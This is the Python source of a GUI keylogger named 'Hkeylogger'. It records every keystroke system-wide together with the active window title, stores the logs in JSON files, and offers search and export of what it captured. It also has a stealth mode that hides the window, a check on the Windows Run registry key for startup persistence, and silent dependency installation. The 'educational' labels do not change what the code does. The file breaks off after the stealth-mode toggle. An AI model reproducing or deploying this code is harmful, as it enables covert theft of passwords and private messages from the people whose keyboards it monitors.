import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
import json
import time
import os
from datetime import datetime
import sys
import subprocess

# Try to import ctypes for Windows API
try:
    import ctypes
    from ctypes import wintypes
    CTYPES_AVAILABLE = True
except ImportError:
    CTYPES_AVAILABLE = False
    print("Warning: ctypes not available. Application tracking will be limited.")

# Global variables for dependencies
PYNPUT_AVAILABLE = False
PIL_AVAILABLE = False
keyboard = None
Image = None
ImageTk = None

# Try to import optional dependencies with error handling
def install_dependency(package_name, import_name=None):
    """Try to install a package if it's not available"""
    if import_name is None:
        import_name = package_name
    try:
        print(f"{package_name} not found. Attempting to install...")
        subprocess.check_call(
            [sys.executable, "-m", "pip", "install", package_name, "--quiet"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=60
        )
        print(f"{package_name} installed successfully!")
        return True
    except Exception as e:
        print(f"Warning: Could not install {package_name}: {e}")
        return False

# Try to import pynput - defer import to avoid exe errors
PYNPUT_AVAILABLE = False
keyboard = None

def _import_pynput():
    """Import pynput keyboard module - called when needed"""
    global PYNPUT_AVAILABLE, keyboard
    if PYNPUT_AVAILABLE and keyboard is not None:
        return True
    
    try:
        from pynput import keyboard
        PYNPUT_AVAILABLE = True
        return True
    except ImportError as e:
        # Only try to install if not frozen (exe)
        if not getattr(sys, 'frozen', False):
            if install_dependency("pynput"):
                try:
                    from pynput import keyboard
                    PYNPUT_AVAILABLE = True
                    return True
                except ImportError:
                    pass
        else:
            # In exe, show helpful error
            print(f"pynput import error in exe: {e}")
        return False

# Try to import PIL/Pillow
try:
    from PIL import Image, ImageTk
    PIL_AVAILABLE = True
except ImportError:
    PIL_AVAILABLE = False
    if install_dependency("Pillow"):
        try:
            from PIL import Image, ImageTk
            PIL_AVAILABLE = True
        except ImportError:
            pass

# Handle resource path for PyInstaller
def resource_path(relative_path):
    """Get absolute path to resource, works for dev and for PyInstaller"""
    try:
        # PyInstaller creates a temp folder and stores path in _MEIPASS
        base_path = sys._MEIPASS
    except Exception:
        # Get the directory where the script is located
        if getattr(sys, 'frozen', False):
            base_path = os.path.dirname(sys.executable)
        else:
            base_path = os.path.dirname(os.path.abspath(__file__))
    return os.path.join(base_path, relative_path)

# Windows API functions for getting active window
def get_active_window_title():
    """Get the title of the currently active window on Windows"""
    if not CTYPES_AVAILABLE:
        return "Unknown"
    
    try:
        # Use windll.user32 safely
        if not hasattr(ctypes, 'windll') or not hasattr(ctypes.windll, 'user32'):
            return "Unknown"
        
        user32 = ctypes.windll.user32
        
        # Get handle to foreground window
        try:
            hwnd = user32.GetForegroundWindow()
        except:
            return "Unknown"
        
        if not hwnd:
            return "Unknown"
        
        # Get window title length
        try:
            length = user32.GetWindowTextLengthW(hwnd)
        except:
            return "Unknown"
        
        if length == 0 or length > 1000:  # Sanity check
            return "Unknown"
        
        # Create buffer with proper size
        try:
            buffer = ctypes.create_unicode_buffer(length + 1)
        except:
            return "Unknown"
        
        # Get window title
        try:
            result = user32.GetWindowTextW(hwnd, buffer, length + 1)
        except:
            return "Unknown"
        
        if result == 0:
            return "Unknown"
        
        try:
            title = buffer.value
            if not title or not isinstance(title, str):
                return "Unknown"
            
            # Limit title length
            if len(title) > 200:
                title = title[:200]
            
            # Extract app name from title (usually before " - " or just use full title)
            if " - " in title:
                # Try to get the app name (part after " - " is usually the document/page)
                parts = title.split(" - ")
                if len(parts) > 1:
                    return parts[-1]  # Return the document/page name
                return parts[0]  # Return app name
            return title if title else "Unknown"
        except:
            return "Unknown"
    except Exception:
        # Silently fail and return Unknown
        return "Unknown"

class HKeylogger:
    def __init__(self, root):
        self.root = root
        try:
            self.root.title("Hkeylogger - Advanced Keylogger")
            self.root.geometry("1200x950")
            self.root.resizable(True, True)
        except Exception as e:
            print(f"Error setting window properties: {e}")
        
        # Try to set icon - handle errors gracefully
        try:
            logo_path = resource_path("logo.png")
            if os.path.exists(logo_path) and PIL_AVAILABLE:
                try:
                    icon_img = Image.open(logo_path)
                    icon_img = icon_img.resize((32, 32), Image.Resampling.LANCZOS)
                    icon_photo = ImageTk.PhotoImage(icon_img)
                    self.root.iconphoto(False, icon_photo)
                except Exception:
                    try:
                        self.root.iconbitmap(logo_path)
                    except:
                        pass
        except Exception:
            pass
        
        # State variables
        self.is_logging = False
        self.listener = None
        self.keys_pressed = 0
        self.start_time = None
        self.log_buffer = []
        self.log_file = "keylog.json"
        self.app_stats = {}  # Track application usage statistics
        self.current_app = "Unknown"  # Current active application
        self.stealth_mode = False  # Stealth mode flag
        self.tray_icon = None  # System tray icon
        self.hotkey_listener = None  # Global hotkey listener for exiting stealth
        self.pressed_keys = set()  # Track pressed keys for hotkey
        
        # Setup GUI
        try:
            self.setup_gui()
        except Exception as e:
            error_msg = f"Failed to setup GUI: {str(e)}"
            print(error_msg)
            try:
                import traceback
                traceback.print_exc()
            except:
                pass
            try:
                messagebox.showerror("Error", error_msg)
            except:
                pass
            # Don't raise - try to continue with basic functionality
        
        # Load existing logs and app stats
        try:
            self.load_logs()
            self.load_app_stats()
        except Exception as e:
            print(f"Warning: Could not load existing logs: {e}")
        
        # Check if startup is enabled
        try:
            if CTYPES_AVAILABLE:
                import winreg
                try:
                    key = winreg.OpenKey(
                        winreg.HKEY_CURRENT_USER,
                        r"Software\Microsoft\Windows\CurrentVersion\Run",
                        0, winreg.KEY_READ
                    )
                    try:
                        winreg.QueryValueEx(key, "Hkeylogger")
                        self.startup_enabled = True
                    except:
                        self.startup_enabled = False
                    winreg.CloseKey(key)
                except:
                    self.startup_enabled = False
        except:
            pass
        
    def setup_gui(self):
        """Setup the GUI components"""
        try:
            # Configure dark theme colors (Arkham style)
            self.bg_color = "#0a0a0a"  # Almost black
            self.fg_color = "#d4af37"  # Gold/Orange
            self.accent_color = "#ff8c00"  # Dark orange
            self.dark_panel = "#1a1a1a"  # Dark gray panels
            self.text_color = "#e0e0e0"  # Light gray text
            
            # Configure root window
            self.root.configure(bg=self.bg_color)
            
            # Create custom style
            try:
                style = ttk.Style()
                try:
                    style.theme_use('clam')
                except:
                    try:
                        style.theme_use('default')
                    except:
                        pass
                
                # Configure styles for dark theme
                try:
                    style.configure('TFrame', background=self.bg_color)
                    style.configure('TLabelFrame', background=self.bg_color, foreground=self.fg_color, 
                                  bordercolor=self.accent_color, borderwidth=2)
                    style.configure('TLabelFrame.Label', background=self.bg_color, foreground=self.fg_color,
                                  font=('Arial', 10, 'bold'))
                    style.configure('TLabel', background=self.bg_color, foreground=self.text_color)
                    style.configure('TButton', background=self.dark_panel, foreground=self.fg_color,
                                  borderwidth=2, relief='raised', font=('Arial', 9, 'bold'))
                    style.map('TButton',
                             background=[('active', self.accent_color), ('pressed', '#cc7000')],
                             foreground=[('active', '#ffffff')])
                except:
                    pass
            except:
                pass
            
            # Main container with padding
            main_frame = ttk.Frame(self.root, padding="10", style='TFrame')
            main_frame.grid(row=0, column=0, sticky=(tk.W, tk.E, tk.N, tk.S))
            main_frame.columnconfigure(0, weight=1)
            self.root.columnconfigure(0, weight=1)
            self.root.rowconfigure(0, weight=1)
            
            # Header frame with logo and title
            header_frame = ttk.Frame(main_frame, style='TFrame')
            header_frame.grid(row=0, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 10))
            
            # Logo - handle errors gracefully
            self.logo_photo = None
            try:
                logo_path = resource_path("logo.png")
                if os.path.exists(logo_path) and PIL_AVAILABLE:
                    try:
                        logo_img = Image.open(logo_path)
                        logo_img = logo_img.resize((60, 60), Image.Resampling.LANCZOS)
                        self.logo_photo = ImageTk.PhotoImage(logo_img)
                        logo_label = ttk.Label(header_frame, image=self.logo_photo, background=self.bg_color)
                        logo_label.grid(row=0, column=0, padx=(0, 15), rowspan=2)
                    except Exception as e:
                        print(f"Logo loading error: {e}")
            except Exception as e:
                print(f"Logo path error: {e}")
            
            # Title with Arkham style
            title_label = ttk.Label(header_frame, text="HKEYLOGGER", 
                                  font=("Arial", 28, "bold"), 
                                  foreground=self.fg_color, background=self.bg_color)
            title_label.grid(row=0, column=1, sticky=tk.W, pady=(5, 0))
            
            subtitle_label = ttk.Label(header_frame, text="Advanced Keylogger System", 
                                     font=("Arial", 11, "italic"),
                                     foreground=self.accent_color, background=self.bg_color)
            subtitle_label.grid(row=1, column=1, sticky=tk.W, pady=(0, 5))
            
            # Control panel with dark theme
            control_frame = ttk.LabelFrame(main_frame, text="CONTROL PANEL", padding="10")
            control_frame.grid(row=1, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 10))
            
            # Configure columns for 7 buttons (6 normal + 1 exit stealth that appears conditionally)
            for i in range(7):
                control_frame.columnconfigure(i, weight=1)
            
            # Control buttons - all in one row
            # Start/Stop button
            self.start_stop_btn = ttk.Button(control_frame, text="START LOGGING", 
                                           command=self.toggle_logging, width=14)
            self.start_stop_btn.grid(row=0, column=0, padx=3, pady=6)
            
            # Clear logs button
            clear_btn = ttk.Button(control_frame, text="CLEAR LOGS", 
                                 command=self.clear_logs, width=14)
            clear_btn.grid(row=0, column=1, padx=3, pady=6)
            
            # Export button
            export_btn = ttk.Button(control_frame, text="EXPORT LOGS", 
                                  command=self.export_logs, width=14)
            export_btn.grid(row=0, column=2, padx=3, pady=6)
            
            # Search button
            search_btn = ttk.Button(control_frame, text="SEARCH LOGS", 
                                  command=self.show_search, width=14)
            search_btn.grid(row=0, column=3, padx=3, pady=6)
            
            # Stealth mode button (EDUCATIONAL)
            self.stealth_btn = ttk.Button(control_frame, text="STEALTH MODE", 
                                        command=self.toggle_stealth, width=14)
            self.stealth_btn.grid(row=0, column=4, padx=3, pady=6)
            
            # Exit stealth button (only visible when in stealth mode)
            self.exit_stealth_btn = ttk.Button(control_frame, text="EXIT STEALTH", 
                                              command=self.exit_stealth_mode, width=14)
            # Initially hidden, will be shown when stealth mode is active
            self.exit_stealth_btn.grid(row=0, column=5, padx=3, pady=6)
            self.exit_stealth_btn.grid_remove()  # Hide initially
            
            # Startup button (EDUCATIONAL)
            startup_btn = ttk.Button(control_frame, text="STARTUP", 
                                   command=self.toggle_startup, width=14)
            startup_btn.grid(row=0, column=6, padx=3, pady=6)
            
            # Statistics frame with dark theme
            stats_frame = ttk.LabelFrame(main_frame, text="STATISTICS", padding="10")
            stats_frame.grid(row=2, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 10))
            
            # Stats labels with Arkham style
            self.keys_label = ttk.Label(stats_frame, text="KEYS PRESSED: 0", 
                                       font=("Arial", 11, "bold"),
                                       foreground=self.text_color, background=self.bg_color)
            self.keys_label.grid(row=0, column=0, padx=15, pady=8, sticky=tk.W)
            
            self.time_label = ttk.Label(stats_frame, text="SESSION TIME: 00:00:00", 
                                       font=("Arial", 11, "bold"),
                                       foreground=self.text_color, background=self.bg_color)
            self.time_label.grid(row=0, column=1, padx=15, pady=8, sticky=tk.W)
            
            self.status_label = ttk.Label(stats_frame, text="STATUS: STOPPED", 
                                         font=("Arial", 11, "bold"), 
                                         foreground="#ff4444", background=self.bg_color)
            self.status_label.grid(row=0, column=2, padx=15, pady=8, sticky=tk.W)
            
            # Current app label
            self.current_app_label = ttk.Label(stats_frame, text="APP: Unknown", 
                                             font=("Arial", 10, "bold"),
                                             foreground=self.accent_color, background=self.bg_color)
            self.current_app_label.grid(row=0, column=3, padx=15, pady=8, sticky=tk.W)
            
            # Application statistics frame
            app_stats_frame = ttk.LabelFrame(main_frame, text="APPLICATION STATISTICS", padding="10")
            app_stats_frame.grid(row=3, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 10))
            
            # App stats display (scrollable)
            self.app_stats_text = scrolledtext.ScrolledText(
                app_stats_frame,
                height=5,
                width=80,
                font=("Consolas", 8),
                bg=self.dark_panel,
                fg=self.text_color,
                insertbackground=self.accent_color,
                selectbackground=self.accent_color,
                selectforeground="#000000",
                borderwidth=1,
                relief='sunken'
            )
            self.app_stats_text.grid(row=0, column=0, sticky=(tk.W, tk.E))
            self.app_stats_text.insert(tk.END, "No application data yet. Start logging to see statistics.\n")
            self.app_stats_text.config(state=tk.DISABLED)
            app_stats_frame.columnconfigure(0, weight=1)
            
            # Log display frame with dark theme
            log_frame = ttk.LabelFrame(main_frame, text="KEY LOGS", padding="10")
            log_frame.grid(row=4, column=0, columnspan=2, sticky=(tk.W, tk.E, tk.N, tk.S), pady=(0, 10))
            main_frame.rowconfigure(4, weight=1)
            main_frame.columnconfigure(0, weight=1)
            
            # Scrolled text widget for logs with Arkham dark theme
            self.log_text = scrolledtext.ScrolledText(
                log_frame, 
                height=20, 
                width=80, 
                font=("Consolas", 9),
                bg=self.dark_panel,
                fg=self.text_color,
                insertbackground=self.accent_color,
                selectbackground=self.accent_color,
                selectforeground="#000000",
                borderwidth=2,
                relief='sunken'
            )
            self.log_text.grid(row=0, column=0, sticky=(tk.W, tk.E, tk.N, tk.S))
            log_frame.columnconfigure(0, weight=1)
            log_frame.rowconfigure(0, weight=1)
            
            # Configure scrollbar style
            style.configure('TScrollbar', background=self.dark_panel, 
                          troughcolor=self.bg_color, borderwidth=1,
                          arrowcolor=self.fg_color, darkcolor=self.dark_panel,
                          lightcolor=self.dark_panel)
            
            # Configure grid weights
            main_frame.columnconfigure(0, weight=1)
            
            # Start update timer for statistics
            self.update_stats()
            
            # Start periodic app name update
            self.update_current_app_periodic()
        except Exception as e:
            print(f"Error in setup_gui: {e}")
            import traceback
            traceback.print_exc()
            raise
        
    def on_press(self, key):
        """Handle key press events"""
        if not PYNPUT_AVAILABLE or keyboard is None:
            return
        try:
            # Get current active application
            try:
                app_name = get_active_window_title()
                if not app_name:
                    app_name = "Unknown"
            except:
                app_name = "Unknown"
            
            self.current_app = app_name
            
            # Update app statistics
            if app_name not in self.app_stats:
                self.app_stats[app_name] = {"keys": 0, "first_seen": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
            self.app_stats[app_name]["keys"] += 1
            
            # Convert key to string
            if hasattr(key, 'char') and key.char:
                key_str = key.char
            elif key == keyboard.Key.space:
                key_str = " "
            elif key == keyboard.Key.enter:
                key_str = "\n[ENTER]"
            elif key == keyboard.Key.tab:
                key_str = "[TAB]"
            elif key == keyboard.Key.backspace:
                key_str = "[BACKSPACE]"
            elif key == keyboard.Key.delete:
                key_str = "[DELETE]"
            elif key == keyboard.Key.shift:
                key_str = "[SHIFT]"
            elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                key_str = "[CTRL]"
            elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
                key_str = "[ALT]"
            elif key == keyboard.Key.esc:
                key_str = "[ESC]"
            else:
                key_str = f"[{str(key).replace('Key.', '')}]"
            
            # Update statistics
            self.keys_pressed += 1
            
            # Create log entry with application info
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            log_entry = {
                "timestamp": timestamp,
                "key": key_str,
                "application": app_name,
                "type": "press"
            }
            
            # Add to buffer
            self.log_buffer.append(log_entry)
            
            # Update GUI IMMEDIATELY - use after(0) for instant update
            try:
                # Update log display instantly - after(0) schedules for next event loop cycle (immediate)
                self.root.after(0, self.update_log_display, key_str, app_name)
                # Update stats less frequently to avoid lag
                if self.keys_pressed % 5 == 0:
                    self.root.after(0, self.update_app_stats_display)
                if self.keys_pressed % 10 == 0:
                    self.root.after(0, self.update_current_app_label, app_name)
            except:
                pass
            
            # Save to file periodically
            if len(self.log_buffer) >= 10:
                self.save_logs()
                
        except Exception as e:
            print(f"Error in on_press: {e}")
    
    def update_log_display(self, key_str, app_name="Unknown"):
        """Update the log display in the GUI - displays keystrokes instantly"""
        try:
            if not hasattr(self, 'log_text') or not self.log_text.winfo_exists():
                return
            
            timestamp = datetime.now().strftime("%H:%M:%S")
            display_app = app_name[:25] + "..." if len(app_name) > 25 else app_name
            
            # Display every keystroke immediately - no buffering, no waiting
            self.log_text.insert(tk.END, f"[{timestamp}] [{display_app}] {key_str}\n")
            # Auto-scroll to bottom
            self.log_text.see(tk.END)
            # Force immediate update
            self.log_text.update_idletasks()
            
        except Exception as e:
            print(f"Error updating log display: {e}")
    
    def update_current_app_label(self, app_name):
        """Update the current application label"""
        try:
            if hasattr(self, 'current_app_label'):
                display_app = app_name[:40] + "..." if len(app_name) > 40 else app_name
                self.current_app_label.config(text=f"APP: {display_app}")
        except Exception as e:
            print(f"Error updating app label: {e}")
    
    def update_app_stats_display(self):
        """Update the application statistics display"""
        try:
            if hasattr(self, 'app_stats_text') and self.app_stats:
                self.app_stats_text.config(state=tk.NORMAL)
                self.app_stats_text.delete(1.0, tk.END)
                
                # Sort apps by key count
                sorted_apps = sorted(self.app_stats.items(), key=lambda x: x[1]["keys"], reverse=True)
                
                self.app_stats_text.insert(tk.END, "TOP APPLICATIONS BY KEYSTROKES:\n")
                self.app_stats_text.insert(tk.END, "=" * 70 + "\n")
                
                for app_name, stats in sorted_apps[:10]:  # Show top 10
                    display_name = app_name[:50] + "..." if len(app_name) > 50 else app_name
                    self.app_stats_text.insert(tk.END, f"{display_name:55} | Keys: {stats['keys']:6} | First: {stats['first_seen']}\n")
                
                self.app_stats_text.config(state=tk.DISABLED)
        except Exception as e:
            print(f"Error updating app stats: {e}")
    
    def toggle_logging(self):
        """Start or stop logging"""
        try:
            if not self.is_logging:
                self.start_logging()
            else:
                self.stop_logging()
        except Exception as e:
            messagebox.showerror("Error", f"Error toggling logging: {str(e)}")
    
    def start_logging(self):
        """Start the keylogger"""
        global PYNPUT_AVAILABLE, keyboard
        
        # Try to import pynput if not already available
        if not PYNPUT_AVAILABLE:
            if not _import_pynput():
                # If we're in an exe, show helpful message
                if getattr(sys, 'frozen', False):
                    messagebox.showerror("Error", 
                        "pynput module is missing from the executable.\n\n"
                        "Please rebuild the exe with:\n"
                        "1. Install pynput: pip install pynput\n"
                        "2. Rebuild: build_exe.bat\n\n"
                        "Or run the Python script directly: python Hkl.py")
                else:
                    # Try to install
                    try:
                        messagebox.showinfo("Installing", "Installing pynput library...\nThis may take a moment.")
                        subprocess.check_call(
                            [sys.executable, "-m", "pip", "install", "pynput", "--quiet"],
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL,
                            timeout=60
                        )
                        if _import_pynput():
                            messagebox.showinfo("Success", "pynput installed successfully!")
                        else:
                            raise Exception("Installation succeeded but import failed")
                    except Exception as e:
                        messagebox.showerror("Error", f"pynput library is not installed.\n\nPlease install it with:\npip install pynput\n\nError: {str(e)}")
                        return
        
        if not PYNPUT_AVAILABLE or keyboard is None:
            messagebox.showerror("Error", "pynput library is required but not available.")
            return
            
        try:
            self.is_logging = True
            self.start_time = time.time()
            self.keys_pressed = 0
            
            # Start keyboard listener
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()
            
            # Update UI
            self.start_stop_btn.config(text="STOP LOGGING")
            self.status_label.config(text="STATUS: RUNNING", foreground="#00ff44")
            
            messagebox.showinfo("Hkeylogger", "Keylogging started successfully!")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to start logging: {str(e)}")
            self.is_logging = False
    
    def stop_logging(self):
        """Stop the keylogger"""
        try:
            self.is_logging = False
            
            # Stop listener
            if self.listener:
                try:
                    self.listener.stop()
                except:
                    pass
                self.listener = None
            
            # Save remaining logs
            self.save_logs()
            
            # Update UI
            self.start_stop_btn.config(text="START LOGGING")
            self.status_label.config(text="STATUS: STOPPED", foreground="#ff4444")
            
            messagebox.showinfo("Hkeylogger", "Keylogging stopped. Logs saved.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to stop logging: {str(e)}")
    
    def save_logs(self):
        """Save logs to JSON file"""
        try:
            # Load existing logs
            existing_logs = []
            if os.path.exists(self.log_file):
                try:
                    with open(self.log_file, 'r', encoding='utf-8') as f:
                        existing_logs = json.load(f)
                except:
                    existing_logs = []
            
            # Append new logs
            if self.log_buffer:
                existing_logs.extend(self.log_buffer)
                self.log_buffer = []
            
            # Save to file
            if existing_logs:
                with open(self.log_file, 'w', encoding='utf-8') as f:
                    json.dump(existing_logs, f, indent=2, ensure_ascii=False)
            
            # Also save app statistics separately
            stats_file = "app_stats.json"
            try:
                with open(stats_file, 'w', encoding='utf-8') as f:
                    json.dump(self.app_stats, f, indent=2, ensure_ascii=False)
            except:
                pass
        except Exception as e:
            print(f"Error saving logs: {e}")
    
    def load_logs(self):
        """Load and display existing logs"""
        try:
            if os.path.exists(self.log_file):
                with open(self.log_file, 'r', encoding='utf-8') as f:
                    logs = json.load(f)
                    self.keys_pressed = len(logs)
                    
                    # Display last 200 entries - each keystroke on its own line
                    if hasattr(self, 'log_text'):
                        for entry in logs[-200:]:
                            timestamp = entry.get('timestamp', '')
                            key = entry.get('key', '')
                            app_name = entry.get('application', 'Unknown')
                            
                            # Rebuild app statistics
                            if app_name not in self.app_stats:
                                self.app_stats[app_name] = {"keys": 0, "first_seen": timestamp}
                            self.app_stats[app_name]["keys"] += 1
                            
                            # Display each keystroke
                            display_app = app_name[:25] + "..." if len(app_name) > 25 else app_name
                            self.log_text.insert(tk.END, f"[{timestamp}] [{display_app}] {key}\n")
                        
                        self.log_text.see(tk.END)
                        if hasattr(self, 'app_stats_text'):
                            self.update_app_stats_display()
        except Exception as e:
            print(f"Error loading logs: {e}")
    
    def load_app_stats(self):
        """Load application statistics from file"""
        try:
            stats_file = "app_stats.json"
            if os.path.exists(stats_file):
                with open(stats_file, 'r', encoding='utf-8') as f:
                    loaded_stats = json.load(f)
                    # Merge with existing stats
                    for app_name, stats in loaded_stats.items():
                        if app_name not in self.app_stats:
                            self.app_stats[app_name] = stats
                        else:
                            # Merge key counts
                            self.app_stats[app_name]["keys"] += stats.get("keys", 0)
        except Exception as e:
            print(f"Error loading app stats: {e}")
    
    def clear_logs(self):
        """Clear all logs"""
        try:
            if messagebox.askyesno("Confirm", "Are you sure you want to clear all logs?"):
                # Clear file
                if os.path.exists(self.log_file):
                    os.remove(self.log_file)
                
                # Clear display
                if hasattr(self, 'log_text'):
                    self.log_text.delete(1.0, tk.END)
                self.keys_pressed = 0
                self.log_buffer = []
                self.app_stats = {}
                
                # Clear app stats display
                if hasattr(self, 'app_stats_text'):
                    self.app_stats_text.config(state=tk.NORMAL)
                    self.app_stats_text.delete(1.0, tk.END)
                    self.app_stats_text.insert(tk.END, "No application data yet. Start logging to see statistics.\n")
                    self.app_stats_text.config(state=tk.DISABLED)
                
                messagebox.showinfo("Hkeylogger", "Logs cleared successfully!")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to clear logs: {str(e)}")
    
    def show_search(self):
        """Show search dialog"""
        try:
            # Create search window
            search_window = tk.Toplevel(self.root)
            search_window.title("Search Logs")
            search_window.geometry("500x200")
            search_window.configure(bg=self.bg_color)
            search_window.transient(self.root)
            search_window.grab_set()
            
            # Search frame
            search_frame = ttk.Frame(search_window, padding="20")
            search_frame.pack(fill=tk.BOTH, expand=True)
            
            # Search label
            search_label = ttk.Label(search_frame, text="Search for:", 
                                   font=("Arial", 11, "bold"),
                                   foreground=self.text_color, background=self.bg_color)
            search_label.pack(pady=(0, 10))
            
            # Search entry
            search_entry = tk.Entry(search_frame, font=("Arial", 11),
                                   bg=self.dark_panel, fg=self.text_color,
                                   insertbackground=self.accent_color)
            search_entry.pack(fill=tk.X, pady=(0, 10), ipady=5)
            search_entry.focus()
            
            # Options frame
            options_frame = ttk.Frame(search_frame)
            options_frame.pack(fill=tk.X, pady=(0, 10))
            
            # Search type
            search_type = tk.StringVar(value="key")
            tk.Radiobutton(options_frame, text="Search in Keys", variable=search_type, 
                          value="key", bg=self.bg_color, fg=self.text_color,
                          selectcolor=self.dark_panel, activebackground=self.bg_color,
                          activeforeground=self.text_color).pack(side=tk.LEFT, padx=10)
            tk.Radiobutton(options_frame, text="Search in Apps", variable=search_type, 
                          value="app", bg=self.bg_color, fg=self.text_color,
                          selectcolor=self.dark_panel, activebackground=self.bg_color,
                          activeforeground=self.text_color).pack(side=tk.LEFT, padx=10)
            
            # Button frame
            button_frame = ttk.Frame(search_frame)
            button_frame.pack(fill=tk.X)
            
            def perform_search():
                query = search_entry.get().strip()
                if not query:
                    messagebox.showwarning("Warning", "Please enter a search term.")
                    return
                
                search_type_val = search_type.get()
                self.filter_logs(query, search_type_val)
                search_window.destroy()
            
            # Search button
            search_btn = ttk.Button(button_frame, text="SEARCH", command=perform_search, width=15)
            search_btn.pack(side=tk.LEFT, padx=5)
            
            # Clear filter button
            clear_filter_btn = ttk.Button(button_frame, text="CLEAR FILTER", 
                                        command=lambda: [self.clear_filter(), search_window.destroy()], width=15)
            clear_filter_btn.pack(side=tk.LEFT, padx=5)
            
            # Cancel button
            cancel_btn = ttk.Button(button_frame, text="CANCEL", 
                                  command=search_window.destroy, width=15)
            cancel_btn.pack(side=tk.LEFT, padx=5)
            
            # Bind Enter key
            search_entry.bind('<Return>', lambda e: perform_search())
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to show search dialog: {str(e)}")
    
    def filter_logs(self, query, search_type="key"):
        """Filter logs based on search query"""
        try:
            if not hasattr(self, 'log_text'):
                return
            
            # Load all logs
            all_logs = []
            if os.path.exists(self.log_file):
                try:
                    with open(self.log_file, 'r', encoding='utf-8') as f:
                        all_logs = json.load(f)
                except:
                    pass
            
            # Add buffer logs
            all_logs.extend(self.log_buffer)
            
            # Filter logs
            filtered_logs = []
            query_lower = query.lower()
            
            for entry in all_logs:
                if search_type == "key":
                    if query_lower in entry.get('key', '').lower():
                        filtered_logs.append(entry)
                elif search_type == "app":
                    if query_lower in entry.get('application', '').lower():
                        filtered_logs.append(entry)
            
            # Clear and display filtered results
            self.log_text.delete(1.0, tk.END)
            
            if filtered_logs:
                self.log_text.insert(tk.END, f"=== SEARCH RESULTS: {len(filtered_logs)} matches for '{query}' ===\n\n")
                # Display each keystroke
                for entry in filtered_logs:
                    timestamp = entry.get('timestamp', '')
                    key = entry.get('key', '')
                    app_name = entry.get('application', 'Unknown')
                    display_app = app_name[:25] + "..." if len(app_name) > 25 else app_name
                    self.log_text.insert(tk.END, f"[{timestamp}] [{display_app}] {key}\n")
            else:
                self.log_text.insert(tk.END, f"No matches found for '{query}'.\n")
            
            self.log_text.see(tk.END)
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to filter logs: {str(e)}")
    
    def clear_filter(self):
        """Clear search filter and show all logs"""
        try:
            # Reload all logs
            self.load_logs()
        except Exception as e:
            print(f"Error clearing filter: {e}")
    
    def export_logs(self):
        """Export logs to a text file"""
        try:
            filename = filedialog.asksaveasfilename(
                defaultextension=".txt",
                filetypes=[("Text files", "*.txt"), ("All files", "*.*")],
                initialfile=f"keylog_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            )
            
            if filename:
                # Load all logs
                all_logs = []
                if os.path.exists(self.log_file):
                    try:
                        with open(self.log_file, 'r', encoding='utf-8') as f:
                            all_logs = json.load(f)
                    except:
                        pass
                
                # Write to text file
                with open(filename, 'w', encoding='utf-8') as f:
                    f.write("Hkeylogger Export\n")
                    f.write("=" * 70 + "\n\n")
                    
                    # Write each keystroke
                    for entry in all_logs:
                        timestamp = entry.get('timestamp', '')
                        key = entry.get('key', '')
                        app_name = entry.get('application', 'Unknown')
                        f.write(f"[{timestamp}] [{app_name}] {key}\n")
                    
                    # Add statistics at the end
                    f.write("\n" + "=" * 70 + "\n")
                    f.write("APPLICATION STATISTICS\n")
                    f.write("=" * 70 + "\n\n")
                    sorted_apps = sorted(self.app_stats.items(), key=lambda x: x[1]["keys"], reverse=True)
                    for app_name, stats in sorted_apps:
                        f.write(f"{app_name}: {stats['keys']} keystrokes (First seen: {stats['first_seen']})\n")
                
                messagebox.showinfo("Hkeylogger", f"Logs exported to:\n{filename}")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to export logs: {str(e)}")
    
    def update_stats(self):
        """Update statistics display"""
        try:
            if hasattr(self, 'keys_label'):
                # Update keys pressed
                self.keys_label.config(text=f"KEYS PRESSED: {self.keys_pressed}")
                
                # Update session time
                if self.is_logging and self.start_time:
                    elapsed = time.time() - self.start_time
                    hours = int(elapsed // 3600)
                    minutes = int((elapsed % 3600) // 60)
                    seconds = int(elapsed % 60)
                    self.time_label.config(text=f"SESSION TIME: {hours:02d}:{minutes:02d}:{seconds:02d}")
                elif not self.is_logging:
                    self.time_label.config(text="SESSION TIME: 00:00:00")
            
            # Schedule next update
            self.root.after(1000, self.update_stats)
        except Exception:
            pass
    
    def update_current_app_periodic(self):
        """Periodically update current app name"""
        try:
            if self.is_logging and hasattr(self, 'current_app_label') and hasattr(self, 'root'):
                try:
                    app_name = get_active_window_title()
                    if app_name and app_name != self.current_app:
                        self.current_app = app_name
                        self.update_current_app_label(app_name)
                except:
                    pass
            
            # Schedule next update
            if hasattr(self, 'root'):
                self.root.after(500, self.update_current_app_periodic)
        except Exception:
            pass
    
    def toggle_stealth(self):
        """Toggle stealth mode - hide window and run in background"""
        try:
            if not self.stealth_mode:
                # Enable stealth mode
                if messagebox.askyesno("Stealth Mode", 
                    "Stealth mode will hide the window and run in background.\n\n"
                    "EDUCATIONAL PURPOSE ONLY - Use responsibly!\n\n"
                    "To exit stealth mode:\n"
                    "• Press Ctrl+Shift+E (anywhere)\n"
                    "• Or right-click the tray icon\n"
                    "• Or create file 'exit_stealth.trigger' in app folder\n\n"
                    "Enable stealth mode?"):
                    self.stealth_mode = True
                    self.stealth_btn.config(text="STEALTH: ON")
                    # Show exit stealth button
                    if hasattr(self, 'exit_stealth_btn'):
                        self.exit_stealth_btn.grid()
                    self.hide_window()
                    self.setup_system_tray()
                    self.setup_stealth_hotkey()  # Setup hotkey to exit stealth
            else:
                # Disable stealth mode
                self.exit_stealth_mode()
        except Exception as e:
            messagebox.showerror("Error", f"Failed to toggle stealth mode: {str(e)}")
    
